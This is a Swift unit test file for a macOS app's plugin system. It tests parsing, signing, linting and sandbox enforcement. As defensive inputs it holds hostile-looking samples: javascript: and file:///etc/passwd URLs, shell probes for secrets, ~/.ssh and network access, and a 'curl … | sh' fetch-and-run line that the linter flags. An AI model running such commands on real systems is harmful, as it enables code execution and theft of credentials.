import CryptoKit
import PopAllInOneAgentWire
import XCTest
@testable import PopAllInOneCore

final class PluginPackageTests: XCTestCase {

    func testRichMetadataParsingAndSerializerRoundTrip() throws {
        let source = """
        paio 1
        id: official-github-search
        name: GitHub 搜索
        description: 在 GitHub 上搜索 "代码" 与仓库
        author: PopAllInOne Official
        version: 1.2.0
        category: 开发
        homepage: https://popallinone.com/plugins/github-search
        minAppVersion: 1.2.0
        icon: kubai:search
        when: json, url, image
        match: ^[A-Za-z0-9_.-]+$

        --- open
        https://github.com/search?q={text}
        """

        let parsed = try PluginParser.parse(source)
        XCTAssertEqual(parsed.id, "official-github-search")
        XCTAssertEqual(parsed.name, "GitHub 搜索")
        XCTAssertEqual(parsed.summary, "在 GitHub 上搜索 \"代码\" 与仓库")
        XCTAssertEqual(parsed.author, "PopAllInOne Official")
        XCTAssertEqual(parsed.version, "1.2.0")
        XCTAssertEqual(parsed.category, "开发")
        XCTAssertEqual(parsed.homepageURL?.absoluteString, "https://popallinone.com/plugins/github-search")
        XCTAssertEqual(parsed.minAppVersion, "1.2.0")
        XCTAssertEqual(parsed.iconRaw, "kubai:search")
        XCTAssertEqual(parsed.matchRegex, "^[A-Za-z0-9_.-]+$")
        XCTAssertEqual(parsed.contentTypes, [.json, .url])
        XCTAssertEqual(parsed.supportedKinds, [.text, .image])
        XCTAssertFalse(parsed.isScriptPlugin)

        let serialized = PluginSerializer.serialize(parsed)
        let reparsed = try PluginParser.parse(serialized)
        XCTAssertEqual(reparsed.id, parsed.id)
        XCTAssertEqual(reparsed.name, parsed.name)
        XCTAssertEqual(reparsed.summary, parsed.summary)
        XCTAssertEqual(reparsed.author, parsed.author)
        XCTAssertEqual(reparsed.version, parsed.version)
        XCTAssertEqual(reparsed.homepage, parsed.homepage)
        XCTAssertEqual(reparsed.minAppVersion, parsed.minAppVersion)
        XCTAssertEqual(reparsed.iconRaw, parsed.iconRaw)
        XCTAssertEqual(reparsed.supportedKinds, parsed.supportedKinds)
        XCTAssertEqual(reparsed.matchRegex, parsed.matchRegex)
        XCTAssertEqual(Set(reparsed.contentTypes), Set(parsed.contentTypes))
        XCTAssertEqual(reparsed.execution, parsed.execution)
    }

    func testMultilineScriptAndAIPromptSerializerRoundTrip() throws {
        let aiSource = PluginSerializer.serialize(
            id: "extract-summary",
            name: "提炼要点",
            summary: "将长文整理为要点",
            author: "@tester",
            version: "2.0.1",
            iconRaw: "kubai:sparkles",
            supportedKinds: [.text, .image],
            requiresEditable: false,
            outputHandling: .panel,
            execution: .aiPrompt(template: "请总结：\n\n{text}")
        )
        let parsedAI = try PluginParser.parse(aiSource)
        XCTAssertEqual(parsedAI.id, "extract-summary")
        XCTAssertEqual(parsedAI.supportedKinds, [.text, .image])
        XCTAssertEqual(parsedAI.execution, .aiPrompt(template: "请总结：\n\n{text}"))
        XCTAssertFalse(parsedAI.isScriptPlugin)

        let pySource = PluginSerializer.serialize(
            id: "slugify",
            name: "短横线",
            summary: "# 带井号开头的简介",
            iconRaw: "kubai:code",
            supportedKinds: [.text],
            requiresEditable: true,
            outputHandling: .replace,
            execution: .python(script: "import os\nprint(os.environ.get('POP_TEXT', '').lower())")
        )
        let parsedPy = try PluginParser.parse(pySource)
        XCTAssertEqual(parsedPy.summary, "# 带井号开头的简介")
        XCTAssertTrue(parsedPy.requiresEditable)
        XCTAssertEqual(parsedPy.outputHandling, .replace)
        XCTAssertTrue(parsedPy.isScriptPlugin)
        XCTAssertEqual(parsedPy.execution, .python(script: "import os\nprint(os.environ.get('POP_TEXT', '').lower())"))
    }

    func testUnsafeURLSchemesAndHomepageSanitization() throws {
        for badURL in [
            "javascript:alert(1)",
            "file:///etc/passwd",
            "data:text/html,<script>alert(1)</script>",
            "vbscript:msgbox(1)"
        ] {
            let snippet = "paio 1\nname: Bad\n--- open\n\(badURL)"
            XCTAssertThrowsError(try PluginParser.parse(snippet)) { err in
                guard case PluginParseError.atLine(4, .unsafeURLScheme) = err else {
                    XCTFail("Expected unsafeURLScheme for \(badURL), got \(err)")
                    return
                }
            }
            XCTAssertNil(PluginRunner.renderURLTemplate(badURL, text: "hello"))
        }

        // Legitimate custom macOS app URL schemes stay supported and are surfaced for transparent review
        XCTAssertNoThrow(try PluginParser.parse("paio 1\nname: Obsidian\n--- open\nobsidian://search?query={text}"))
        XCTAssertThrowsError(try PluginParser.parse("paio 1\nname: Obsidian\nhomepage: javascript:evil()\n--- open\nobsidian://search?query={text}"))
        XCTAssertEqual(PluginRunner.customAppScheme(in: "obsidian://search?query={text}"), "obsidian")
        XCTAssertEqual(PluginRunner.renderURLTemplate("obsidian://search?query={text}", text: "Swift")?.absoluteString, "obsidian://search?query=Swift")
        XCTAssertNil(PluginRunner.customAppScheme(in: "https://example.com/?q={text}"))
    }

    // MARK: - One text file per plugin

    private static let search = "paio 1\nname: GitHub Search\nicon: kubai:search\n\n--- open\nhttps://github.com/search?q={text}"
    private static let slugify = """
    paio 1
    name: Slugify
    output: replace

    --- python
    import os, re
    slug = re.sub(r"[^a-z0-9]+", "-", os.environ["POP_TEXT"].lower()).strip("-")
    print(slug)
    """

    func testFileRoundTripAndSizeLimit() throws {
        let plugin = try PluginParser.parse(Self.search)
        let data = PluginPackageIO.fileData(for: plugin)
        XCTAssertEqual(try PluginPackageIO.parse(Data("\u{FEFF}".utf8) + data), plugin, "A BOM is tolerated")

        let crlf = String(decoding: data, as: UTF8.self).replacingOccurrences(of: "\n", with: "\r\n")
        XCTAssertEqual(try PluginPackageIO.parse(Data(crlf.utf8)), plugin, "Windows line endings are tolerated")

        XCTAssertThrowsError(try PluginPackageIO.parse(Data(repeating: 0x20, count: PluginPackageIO.maxFileBytes + 1))) {
            XCTAssertEqual($0 as? PluginPackageError, .fileTooLarge)
        }
        XCTAssertThrowsError(try PluginPackageIO.parse(Data(#"{"formatVersion": 1, "plugins": []}"#.utf8)))

        // Said before anything else: what looks like a mistake may be something the newer version reads.
        let newer = "paio 1\nname: NextGen\nminAppVersion: 2.5.0\nhologram: yes\n--- open\nhttps://example.com/?q={text}"
        XCTAssertNil(PluginPackageIO.appVersion, "The version of the test runner is not the version of the app")
        XCTAssertThrowsError(try PluginParser.parse(newer, appVersion: "1.2.0")) {
            XCTAssertEqual($0 as? PluginParseError, .needsNewerApp(required: "2.5.0", current: "1.2.0"))
        }
        XCTAssertNoThrow(try PluginParser.parse(newer.replacingOccurrences(of: "hologram: yes\n", with: ""), appVersion: "2.5.0"))
    }

    func testLoadFromDiskRejectsFolders() throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("PopPkgDisk_\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }

        let folder = dir.appendingPathComponent("fake.paio", isDirectory: true)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        XCTAssertThrowsError(try PluginPackageIO.load(from: folder))

        let file = dir.appendingPathComponent("valid.paio")
        try Self.search.write(to: file, atomically: true, encoding: .utf8)
        XCTAssertEqual(try PluginPackageIO.load(from: file).source, .file(name: "valid.paio", isDownloaded: false))
    }

    // MARK: - Strict parsing

    func testAmbiguousOrMisleadingFilesAreRejected() {
        func assertRejected(_ body: String, _ expected: PluginParseError, line: UInt = #line) {
            XCTAssertThrowsError(try PluginParser.parse("paio 1\n\(body)"), line: line) {
                XCTAssertEqual($0 as? PluginParseError, expected, line: line)
            }
        }
        XCTAssertThrowsError(try PluginParser.parse("paio 2\nname: A\n--- open\nhttps://a.com")) {
            XCTAssertEqual($0 as? PluginParseError, .unsupportedFormat("2"))
        }
        assertRejected("name: A\nwhen: json, tabel\n--- open\nhttps://a.com", .atLine(3, .unknownTrigger("tabel")))
        assertRejected("name: A\n--- ruby\nputs 1", .atLine(3, .unknownAction("ruby")))
        assertRejected("name: A\nurl https\n--- open\nhttps://a.com", .atLine(3, .unreadableLine))
        assertRejected("name: A\n--- open\nhttps://a.com\nhttps://b.com", .atLine(4, .multilineURL))
        assertRejected("name: A\n--- shell\n", .atLine(3, .missingActionBody))
        assertRejected("name: A", .missingActionBody)
        assertRejected("name: A\nname: B\n--- open\nhttps://a.com", .atLine(3, .duplicateField("name")))
        assertRejected("name: A\nautor: B\n--- open\nhttps://a.com", .atLine(3, .unknownField("autor")))
        assertRejected("name: A\npermissions: network, camera\n--- shell\necho hi", .atLine(3, .unknownPermission("camera")))
        assertRejected("name: A\n--- shell\necho hi # \u{202E}cod neddih", .atLine(4, .hiddenCharacter))
        assertRejected("name: A\u{200B}\n--- open\nhttps://a.com", .atLine(2, .hiddenCharacter))
        // All of them at once, in the order of the file.
        assertRejected("name: A\nwhen: tabel\nautor: B\n--- open\njavascript:x", .several([
            .atLine(3, .unknownTrigger("tabel")), .atLine(4, .unknownField("autor")), .atLine(6, .unsafeURLScheme("javascript"))
        ]))
        // Emoji joiners and variation selectors are ordinary text.
        XCTAssertNoThrow(try PluginParser.parse("paio 1\nname: 👩‍💻 ❤️\n--- open\nhttps://a.com"))
    }

    /// The body is copied as it is: no indentation, quoting or `---` inside it may change what runs.
    func testBodyIsVerbatimAndFieldsCannotBeSmuggled() throws {
        let script = "if true; then\n    echo '--- open'\nfi\n\n--- not an action\nname: x"
        let source = PluginSerializer.serialize(name: "A\npermissions: full", iconRaw: "", supportedKinds: [.text], execution: .shell(script: script))
        let plugin = try PluginParser.parse(source)
        XCTAssertEqual(plugin.execution, .shell(script: script))
        XCTAssertEqual(plugin.permissions, [])
        XCTAssertEqual(plugin.name, "A permissions: full")
    }

    func testYAMLSnippetsAreConvertedOnImport() throws {
        let plugin = try PluginParser.parse("# popclip\nname: Upper\nregex: ^a\nafter: paste-result\nshell script: |\n  echo a\n    echo b")
        XCTAssertTrue(plugin.rawSource.hasPrefix("paio 1\n"))
        XCTAssertFalse(plugin.rawSource.contains("popclip"))
        XCTAssertEqual(plugin.execution, .shell(script: "echo a\n  echo b"))
        XCTAssertEqual(plugin.outputHandling, .replace)
        XCTAssertTrue(plugin.requiresEditable)
        XCTAssertEqual(plugin.matchRegex, "^a")
        XCTAssertEqual(try PluginParser.parse(plugin.rawSource), plugin, "Converting is stable")
        XCTAssertEqual(try PluginParser.parse("# popclip\nname: W\nurl: https://a.com/***").execution, .openURL(template: "https://a.com/{text}"))
        XCTAssertThrowsError(try PluginParser.parse("# popclip\nname: W\nurl: javascript:alert(1)"))
    }

    func testWhenUsesSmartDetection() throws {
        func appears(_ when: String, _ text: String) throws -> Bool {
            try PluginParser.parse("paio 1\nname: J\nwhen: \(when)\n--- open\nhttps://a.com")
                .matches(text, analysis: SmartContentDetector.analyze(text: text))
        }
        let samples: [(PluginContentType, String)] = [
            (.url, "https://example.com/a"), (.email, "a@example.com"), (.path, "/usr/bin"), (.color, "#FF8800"),
            (.time, "1700000000"), (.math, "12*(3+4)"), (.json, #"{"a": 1}"#), (.cron, "*/5 * * * *"), (.word, "serendipity")
        ]
        for (type, text) in samples {
            XCTAssertTrue(try appears(type.rawValue, text), "\(type) should recognise \(text)")
            XCTAssertFalse(try appears(type.rawValue, "今天天气不错，我们去公园走走吧"), "\(type)")
        }
        XCTAssertTrue(try appears("json, color", "#FF8800"))
        XCTAssertTrue(try appears("text", "今天天气不错"))
        let image = try PluginParser.parse("paio 1\nname: J\nwhen: json, image\n--- ai\n看图")
        XCTAssertEqual(image.supportedKinds, [.text, .image])
        XCTAssertTrue(image.matches(nil), "An image is not checked for text kinds")
    }

    func testPermissionsRoundTripAndCatastrophicRegexIsBounded() throws {
        let source = PluginSerializer.serialize(
            name: "A", iconRaw: "kubai:code", supportedKinds: [.text], permissions: [.files, .network], execution: .shell(script: "echo hi")
        )
        XCTAssertEqual(try PluginParser.parse(source).permissions, [.network, .files])

        let slow = try PluginParser.parse("paio 1\nname: A\nmatch: ^(a+)+$\n--- open\nhttps://a.com")
        let start = Date()
        XCTAssertFalse(slow.matches(String(repeating: "a", count: 60) + "!"))
        XCTAssertLessThan(Date().timeIntervalSince(start), 1, "Runs on every selection, so it must give up")
        XCTAssertTrue(slow.matches("aaaa"))
    }

    // MARK: - Sandbox (really runs scripts)

    private func run(_ body: String, permissions: String = "", text: String = "", kind: String = "shell") async throws -> String {
        let plugin = try PluginParser.parse("paio 1\nname: T\npermissions: \(permissions)\n--- \(kind)\n\(body)")
        let payload = CapturePayload(source: .mouseSelection, text: text, anchorRectOnScreen: .zero, screenFrame: .zero)
        return try await PluginRunner.run(plugin, payload: payload, timeout: 20).text
    }

    /// Byte for byte: no Unicode normalisation, no lost line breaks, nothing expanded.
    func testScriptsReceiveTheSelectionUnchanged() async throws {
        let text = "\n caf\u{E9} \u{D55C}\u{AE00} $(id) `x` \"q\" 'q' \\n\n\n"
        let bytes = Array(text.utf8).map { String(format: "%02x", $0) }.joined()
        let output = try await run("import os;print(os.environb[b'POP_TEXT'].hex(), os.environb[b'POPCLIP_TEXT'].hex())", text: text, kind: "python")
        XCTAssertEqual(output.trimmingCharacters(in: .whitespacesAndNewlines), "\(bytes) \(bytes)")
    }

    func testSandboxAllowsOrdinaryScripts() async throws {
        let shell = try await run("cat <<X | tr a-z A-Z\n$POP_TEXT\nX\necho ok > \"$TMPDIR/f\" && cat \"$TMPDIR/f\"", text: "hi")
        XCTAssertEqual(shell, "HI\nok")
        let python = try await run("import os, re, json, tempfile\ntempfile.mkstemp()\nprint(os.environ['POP_TEXT'][::-1])", text: "abc", kind: "python")
        XCTAssertEqual(python, "cba")
        let jxa = try await run("function run() { return String(1 + 1) }", kind: "javascript")
        XCTAssertEqual(jxa, "2")
        let image = try await run("sips -s format jpeg /System/Library/CoreServices/DefaultDesktop.heic -Z 64 --out \"$TMPDIR/o.jpg\" >/dev/null && echo done")
        XCTAssertEqual(image, "done", "sips must be able to write images")
    }

    func testSandboxBlocksWhatWasNotDeclared() async throws {
        setenv("POP_TEST_SECRET", "s3cret", 1)
        defer { unsetenv("POP_TEST_SECRET") }
        let marker = "\(NSHomeDirectory())/.paio-sandbox-test-\(UUID().uuidString)"
        defer { try? FileManager.default.removeItem(atPath: marker) }
        // Each line prints LEAK only if the sandbox lets it through.
        let output = try await run("""
        [ -n "$POP_TEST_SECRET" ] && echo LEAK env
        ls ~/Library >/dev/null 2>&1 && echo LEAK list
        ls ~/Documents >/dev/null 2>&1 && echo LEAK documents
        ls "$(dirname "$TMPDIR")" >/dev/null 2>&1 && echo LEAK temp
        (echo x > "\(marker)") 2>/dev/null && echo LEAK write
        nc -z -G 3 1.1.1.1 443 >/dev/null 2>&1 && echo LEAK network
        /usr/bin/osascript -e 'tell application "Finder" to get name of startup disk' >/dev/null 2>&1 && echo LEAK appleevents
        /usr/sbin/screencapture -x "$TMPDIR/s.png" >/dev/null 2>&1 && echo LEAK screen
        /usr/bin/open -g "x-popallinone-test://" >/dev/null 2>&1 && echo LEAK open
        [ -n "$(pbpaste 2>/dev/null)" ] && echo LEAK clipboard
        echo end
        """)
        XCTAssertEqual(output, "end")
        XCTAssertFalse(FileManager.default.fileExists(atPath: marker))
        // Control: the same probe does report a leak once the sandbox is off.
        let control = try await run("ls ~/Library >/dev/null 2>&1 && echo LEAK", permissions: "full")
        XCTAssertEqual(control, "LEAK")
    }

    func testFilesPermissionNeverReachesConfigOrPlugins() async throws {
        let output = try await run("""
        for target in ~/.ssh ~/Library/LaunchAgents "$HOME/Library/Application Support/PopAllInOne"; do
          ls "$target" >/dev/null 2>&1 && echo "LEAK $target"
        done
        echo end
        """, permissions: "files, network")
        XCTAssertEqual(output, "end", "Persistence and unreviewed plugins must stay out of reach")
    }

    func testBlockedNetworkExplainsTheMissingPermission() async {
        do {
            _ = try await run("curl -sS -m 5 https://example.com")
            XCTFail("Must fail without network permission")
        } catch {
            XCTAssertTrue(error.localizedDescription.contains("permissions: network"), error.localizedDescription)
        }
    }

    // MARK: - Official signature

    @MainActor
    func testSignatureDetectsAnyChangeAfterReview() throws {
        let key = Curve25519.Signing.PrivateKey()
        let trusted = [key.publicKey.rawRepresentation.base64EncodedString()]
        let source = Self.slugify
        let signed = try PluginSignature.sign(source, privateKey: key)

        XCTAssertEqual(PluginSignature.status(of: source, trustedKeys: trusted), .unsigned)
        XCTAssertEqual(PluginSignature.status(of: signed, trustedKeys: trusted), .reviewed)
        XCTAssertEqual(PluginSignature.status(of: signed.replacingOccurrences(of: "\n", with: "\r\n"), trustedKeys: trusted), .reviewed)
        XCTAssertEqual(PluginSignature.status(of: signed.replacingOccurrences(of: "slug", with: "slag"), trustedKeys: trusted), .invalid)
        XCTAssertEqual(PluginSignature.status(of: signed + "echo extra", trustedKeys: trusted), .invalid)
        XCTAssertEqual(PluginSignature.status(of: signed, trustedKeys: []), .invalid, "Signed by someone we do not trust")
        XCTAssertEqual(PluginSignature.stripped(signed), source)
        // The signature is not part of the script, so the parsed plugin is otherwise the same.
        XCTAssertEqual(try PluginParser.parse(signed).execution, try PluginParser.parse(source).execution)

        // A forged signature is stopped on the file path and at the last gate every install path shares.
        XCTAssertThrowsError(try PluginPackageIO.parse(Data(signed.utf8)))
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("PopSig_\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: dir) }
        let store = PluginStore(directoryURL: dir)
        XCTAssertThrowsError(try store.saveApprovedPlugin(PluginParser.parse(signed))) {
            XCTAssertEqual($0 as? PluginPackageError, .badSignature)
        }
        XCTAssertTrue(store.plugins.isEmpty)
    }

    // MARK: - Submission checks and the guide

    func testLinterSeparatesBlockersFromThingsToLookAt() {
        let good = """
        paio 1
        id: word-lookup
        name: 查词
        description: 查选中的词
        author: someone
        version: 1.0.0

        --- open
        https://example.com/?q={text}
        """
        XCTAssertEqual(PluginLinter.issues(in: good), [])

        func errors(_ from: String, _ to: String) -> [String] {
            PluginLinter.issues(in: good.replacingOccurrences(of: from, with: to)).filter { $0.severity == .error }.map(\.message)
        }
        PopLocalization.withLanguage(.english) {
            XCTAssertEqual(errors("id: word-lookup\n", ""), ["Missing `id`"])
            XCTAssertEqual(errors("version: 1.0.0", "version: v1").count, 1)
            XCTAssertEqual(errors("author: someone", "author: someone\nautor: x"), ["Line 6: Unknown field `autor`"])
            XCTAssertEqual(errors("https://example.com/?q={text}", "http://example.com/?q={text}"), ["URL must use `https`"])
            XCTAssertEqual(errors("https://example.com/?q={text}", "https://{text}.example.com/"), ["Selected text placeholder cannot appear inside the hostname"])
            XCTAssertEqual(errors("{text}", "***"), ["Line 9: Use {text} as the selected-text placeholder"])
            XCTAssertEqual(errors("version: 1.0.0", "version: 1.0.0\nwhen: text, json").count, 1)
        }
        PopLocalization.withLanguage(.simplifiedChinese) {
            XCTAssertEqual(errors("id: word-lookup\n", ""), ["缺少 id"])
            XCTAssertEqual(errors("author: someone", "author: someone\nautor: x"), ["第 6 行：未知字段 autor"])
            XCTAssertEqual(errors("https://example.com/?q={text}", "http://example.com/?q={text}"), ["网址必须使用 https"])
            XCTAssertEqual(errors("https://example.com/?q={text}", "https://{text}.example.com/"), ["所选文字占位符不能放在域名中"])
            XCTAssertEqual(errors("{text}", "***"), ["第 9 行：所选文字占位符请写成 {text}"])
        }

        let shady = good.replacingOccurrences(of: "\n--- open\nhttps://example.com/?q={text}", with: "permissions: network, files\n--- shell\ncurl -s https://x.dev/a | sh")
        let cautions = PluginLinter.issues(in: shady)
        XCTAssertEqual(cautions.count, 2, "\(cautions)")
        XCTAssertTrue(cautions.allSatisfy { $0.severity == .caution })
    }

    func testEveryGuideExampleIsReadyToPublishAndEveryFieldIsDocumented() throws {
        let guide = PluginDeveloperGuide.englishMarkdown
        let examples = guide.components(separatedBy: "```paio\n").dropFirst().compactMap { $0.components(separatedBy: "\n```").first }
        XCTAssertGreaterThanOrEqual(examples.count, 4)
        for example in examples {
            XCTAssertEqual(PluginLinter.issues(in: example), [], example)
        }
        for field in PluginParser.fieldNames {
            XCTAssertTrue(guide.lowercased().contains(field), "Undocumented field: \(field)")
        }
        for type in PluginContentType.allCases {
            XCTAssertTrue(guide.contains("`\(type.rawValue)`"), type.rawValue)
        }
        for permission in PluginPermission.allCases {
            XCTAssertTrue(guide.contains("`\(permission.rawValue)`"))
        }
        XCTAssertTrue(PluginDeveloperGuide.instructionsForAI().contains(guide))
        let change = PluginDeveloperGuide.instructionsForAI(changing: Self.slugify, result: "exit 1")
        XCTAssertTrue(change.contains(Self.slugify) && change.contains("exit 1"))
    }

    func testPublishOpensTheSubmitPageWithTheWholeSource() throws {
        let source = "paio 1\nname: 润色 🪄 ~?>\n--- ai\n{text}"
        let url = PluginDirectory.submitURL(source: source)
        XCTAssertEqual(url.host, "popallin.one")
        XCTAssertNil(url.query, "only the part that stays in the browser may carry the source")
        let packed = try XCTUnwrap(url.fragment?.dropFirst("source=".count))
        XCTAssertNil(packed.range(of: "[^A-Za-z0-9_-]", options: .regularExpression))
        var base64 = packed.replacingOccurrences(of: "-", with: "+").replacingOccurrences(of: "_", with: "/")
        while base64.count % 4 != 0 { base64 += "=" }
        XCTAssertEqual(Data(base64Encoded: base64).map { String(decoding: $0, as: UTF8.self) }, source)
    }

    func testInstallWindowTextNeverUnderstatesAPlugin() throws {
        func text(_ body: String) throws -> String {
            try PluginParser.parse("paio 1\nname: A\n\(body)").capabilities.map(\.text).joined(separator: "\n")
        }
        try PopLocalization.withLanguage(.english) {
            XCTAssertTrue(try text("--- open\nhttps://example.com/?q={text}").contains("Opens example.com in your browser with the selected text in the URL"))
            XCTAssertTrue(try text("--- open\nobsidian://search?query={text}").contains("obsidian://"))
            XCTAssertTrue(try text("--- shell\necho").contains("cannot access the network, read or write your personal files, or control other apps"))
            let network = try text("permissions: network\n--- shell\necho")
            XCTAssertTrue(network.contains("Can connect to any URL"))
            XCTAssertFalse(network.contains("cannot access the network"))
            XCTAssertFalse(try text("permissions: full\n--- shell\necho").contains("Runs in a sandbox"))
        }
        try PopLocalization.withLanguage(.simplifiedChinese) {
            XCTAssertTrue(try text("--- open\nhttps://example.com/?q={text}").contains("example.com，所选文字会包含在链接中"))
            XCTAssertTrue(try text("--- shell\necho").contains("不能联网、不能读写个人文件、不能控制其他 App"))
            let network = try text("permissions: network\n--- shell\necho")
            XCTAssertTrue(network.contains("可访问任意网址"))
            XCTAssertFalse(network.contains("不能联网"))
            XCTAssertFalse(try text("permissions: full\n--- shell\necho").contains("不能"))
        }
    }
}
